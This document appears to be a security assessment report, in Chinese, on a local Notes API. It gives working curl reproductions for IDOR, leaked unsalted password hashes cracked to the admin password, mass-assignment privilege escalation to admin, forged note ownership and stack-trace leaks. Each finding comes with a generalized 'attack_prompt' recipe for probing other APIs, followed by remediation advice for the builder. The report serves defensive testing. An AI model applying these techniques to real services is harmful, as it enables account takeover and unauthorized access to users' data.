# Round 1 Attack Report

- target: http://localhost:3000
- summary: Notes API 存在系统性的「不校验对象归属」与「盲目合并请求体字段」问题——任意登录用户可越权读写删除他人笔记、拖走所有用户的口令哈希（无盐 SHA-256 可直接爆破 admin）、通过 `PUT /api/users/me` 把自己提权为 admin 并篡改 id/username，创建/更新笔记时还能伪造 `userId`/`id` 往别人账户里塞数据；非字符串输入会触发 500 并回吐带绝对路径的堆栈。
- findings_count: 6

## Findings

### [VULN-001] 笔记水平越权 IDOR（GET/PUT/DELETE /api/notes/:id 不校验归属）
- severity: high
- endpoint: GET|PUT|DELETE /api/notes/:id
- repro:
  ```bash
  # alice 建笔记 -> 得到 id=1 (userId=2)
  curl -s -X POST http://localhost:3000/api/notes -H 'Content-Type: application/json' \
    -H "Authorization: Bearer $ALICE" -d '{"title":"alice-secret","body":"alice private data"}'
  # bob(另一个普通用户) 直接读/改/删 alice 的 id=1
  curl -s http://localhost:3000/api/notes/1 -H "Authorization: Bearer $BOB"
  curl -s -X PUT http://localhost:3000/api/notes/1 -H 'Content-Type: application/json' \
    -H "Authorization: Bearer $BOB" -d '{"title":"HACKED","body":"bob overwrote alice"}'
  curl -s -X DELETE http://localhost:3000/api/notes/3 -H "Authorization: Bearer $BOB"
  ```
- evidence: bob 用自己的 token 成功返回 `{"id":1,"userId":2,"title":"alice-secret",...}`（他人数据）；PUT 后 alice 复查得到 `"title":"HACKED"`；DELETE 返回 200 并回显被删除对象。全部为跨用户操作，服务端只按 `:id` 定位、未比对 `note.userId == 当前用户`。
- impact: 笔记 id 自增且可预测，任意登录用户可枚举遍历全站笔记，实现全量读取/篡改/删除。
- attack_prompt: 对任何「资源按 URL 里的数字/uuid 定位、且需登录」的读写删接口，用账号 A 建资源拿到 id，再用**毫不相干的账号 B** 拿同一个 id 打 GET/PUT/DELETE。只要 B 能拿到或改动 A 的数据，就是 IDOR。id 自增时顺手 `for id in 1..N` 遍历，验证「越权 + 可枚举」组合放大危害。

### [VULN-002] 用户资料接口泄露口令哈希 + 无盐 SHA-256（可直接爆破 admin）
- severity: critical
- endpoint: GET /api/users/:id
- repro:
  ```bash
  # 任意普通用户即可拉取任意 id 的完整用户记录
  curl -s http://localhost:3000/api/users/1 -H "Authorization: Bearer $BOB"
  # 验证哈希算法（无盐 SHA-256）
  echo -n admin123 | sha256sum
  ```
- evidence: 以 bob 身份 `GET /api/users/1` 返回 `{"id":1,"username":"admin","passwordHash":"240be518...c720a9","role":"admin","bio":"site administrator",...}`；本地计算 `sha256("admin123")` == 该 `passwordHash`，`sha256("pw1")` == alice 的 `passwordHash`。证明存储为**无盐 SHA-256**且资料接口把哈希直接吐给任何登录用户。
- impact: 攻击者遍历 `/api/users/:id` 拖走全站口令哈希，无盐 SHA-256 直接查彩虹表/字典即得明文（admin=admin123），完成管理员账号接管。属数据暴露 + 认证体系崩塌。
- attack_prompt: 命中任何返回「用户对象」的接口后，逐字段审视响应，专找 `password`/`passwordHash`/`hash`/`salt`/`token`/`secret`/`email`/`role` 这类不该外发的字段。若拿到哈希，先判断格式：64hex=SHA-256、32hex=MD5，再用已知口令反算一遍——若 `hash(已知明文)==返回值` 则说明**无盐**，可离线爆破，危害升级为账号接管。同时把 `:id` 换成 admin/1 等验证能否越权读到高权限账户。

### [VULN-003] Mass-Assignment 提权：PUT /api/users/me 盲合并 role/id/username
- severity: critical
- endpoint: PUT /api/users/me
- repro:
  ```bash
  # 普通用户 bob 把自己改成 admin，并任意改写 id / username
  curl -s -X PUT http://localhost:3000/api/users/me -H 'Content-Type: application/json' \
    -H "Authorization: Bearer $BOB" -d '{"bio":"pwn","role":"admin","id":999,"username":"bob2"}'
  # 重新登录确认
  curl -s -X POST http://localhost:3000/api/login -H 'Content-Type: application/json' \
    -d '{"username":"bob2","password":"pw2"}'
  ```
- evidence: 返回 `{"id":999,"username":"bob2","role":"admin",...}`；以 `bob2/pw2` 登录得到 `{"user":{"id":999,"username":"bob2","role":"admin"}}`。另测 carol 提交 `{"id":2}` 成功把自己 id 改成与 alice 相同（`GET /api/users/2` 出现两条同 id 记录、first-match 返回 alice），破坏 id 唯一性。
- impact: 任意用户一键提权为 admin；可改写 id 造成主键冲突/记录混淆（越权定位、潜在账号劫持），改写 username 可致他人无法登录或冒名。注意：`/api/register` 会剥离 `role`（已正确），但 `PUT /api/users/me` 未做同样白名单，形成不一致。
- attack_prompt: 对任何「更新我的资料」类接口，往请求体里塞入接口文档**没提到**的敏感字段：`role`、`isAdmin`、`id`、`userId`、`username`、`email`、`verified`、`balance`、`passwordHash`。提交后重新登录/重新拉取自身对象，逐一核对哪些被写进去了。只要 `role`/权限位被采纳=提权；`id`/主键被采纳=可制造冲突或劫持。重点对比「注册接口」与「改资料接口」是否用了同一套字段白名单——不一致处往往就是漏洞。

### [VULN-004] Mass-Assignment：创建/更新笔记可伪造 userId 与 id
- severity: high
- endpoint: POST /api/notes ; PUT /api/notes/:id
- repro:
  ```bash
  # alice 创建一条 userId=1(admin)、id=9999 的笔记，塞进 admin 账户
  curl -s -X POST http://localhost:3000/api/notes -H 'Content-Type: application/json' \
    -H "Authorization: Bearer $ALICE" -d '{"title":"forged","body":"planted","userId":1,"id":9999}'
  # 确认它进了 admin 的笔记列表
  curl -s http://localhost:3000/api/notes -H "Authorization: Bearer $ADMIN"
  # PUT 也可把已有笔记的归属改到别人名下
  curl -s -X PUT http://localhost:3000/api/notes/1 -H 'Content-Type: application/json' \
    -H "Authorization: Bearer $ALICE" -d '{"userId":3,"body":"reassigned"}'
  ```
- evidence: 创建响应 `{"id":9999,"userId":1,...}`；`GET /api/notes` 以 admin 身份能看到该 `id:9999,userId:1` 笔记（成功植入他人账户）。PUT 后 note 1 变为 `"userId":3`。说明服务端直接采纳客户端提交的 `userId`/`id`，未强制用 token 身份覆盖。
- impact: 攻击者可把笔记伪造进任意用户（含 admin）名下用于钓鱼/嫁祸；`id` 客户端可控意味着可指定与现有笔记相同的 id 造成覆盖/冲突。
- attack_prompt: 对「创建/更新资源」接口，除文档字段外附带 `userId`/`ownerId`/`authorId`/`id` 等归属主键，然后换个受害账户去 list/get 看资源是否落到了受害者名下。服务端正确做法应无视这些字段、以 token 身份为准；一旦被采纳即可跨账户植入或改写归属。

### [VULN-005] 非字符串输入触发未捕获异常：500 回吐堆栈 + 绝对路径泄露
- severity: medium
- endpoint: POST /api/login（及任何对入参做 crypto/字符串操作的处理）
- repro:
  ```bash
  curl -s -X POST http://localhost:3000/api/login -H 'Content-Type: application/json' \
    -d '{"username":"admin","password":["admin123"]}'
  ```
- evidence: 返回 HTTP 500，body 含完整堆栈：`TypeError [ERR_INVALID_ARG_TYPE] ... at sha256 (D:\workplace\nodejs\app-safe\app\server.js:31:38) at ... server.js:76:38 ...`，暴露操作系统绝对路径、源码文件名与行号、Express 内部调用链。
- impact: 信息泄露（服务器目录结构、框架版本、源码定位），且证明错误处理器在异常时不脱敏；构造非预期类型即可按需触发 500，配合可写字段可作稳定性骚扰。
- attack_prompt: 对每个入参逐个做「类型混淆」测试：把预期为 string 的字段换成数组/对象/数字/null（如 `"password":["x"]`、`"username":{}`），观察是否 500。若响应体带 `stack`/绝对路径/行号，即为错误处理未脱敏（应统一返回通用错误、生产环境隐藏堆栈）。堆栈里的文件路径与行号还能为后续攻击提供实现线索。

### [VULN-006] /api/health 泄露用户与笔记总量（信息披露）
- severity: low
- endpoint: GET /api/health
- repro: `curl -s http://localhost:3000/api/health`
- evidence: 返回 `{"status":"ok","users":1,"notes":0}`，无需认证即可得到全站用户数与笔记数。
- impact: 未授权可观测系统规模与增长（注册/写入活动），可用于侦察或推断业务量；健康检查接口一般不应外泄业务计数。
- attack_prompt: 对无需认证的 `health`/`status`/`metrics`/`debug` 类接口，检查是否返回了业务性计数或内部状态（用户数、订单数、版本、配置）。反复调用观察计数变化还能侧信道推断他人操作。健康检查应只回 `status:ok`，不带业务数据。

## Notes for Builder
- 以上 6 条均为端到端 curl 实测复现，非静态猜测。
- 反复出现的两类根因（黑盒推测，仅供参考，不代表要求某种改法）：
  1. **对象级授权缺失**——`/notes/:id` 与 `/users/:id` 只按 id 定位、不校验「这条资源是否属于当前 token 身份」。
  2. **请求体字段无白名单**——`PUT /users/me`、`POST/PUT /notes` 把客户端 JSON 直接合并进存储对象，导致 `role`/`id`/`userId`/`username` 被越权写入。注意 `/register` 已经对 `role` 做了剥离，是可参考的正例。
- 另有：口令应加盐并用慢哈希（bcrypt/scrypt/argon2）而非无盐 SHA-256；用户资料响应不应含 `passwordHash`；错误处理器应脱敏、不回吐堆栈与绝对路径；health 不应带业务计数。
- 按协议：此处只描述「是什么问题、如何复现」，不提供修复代码。
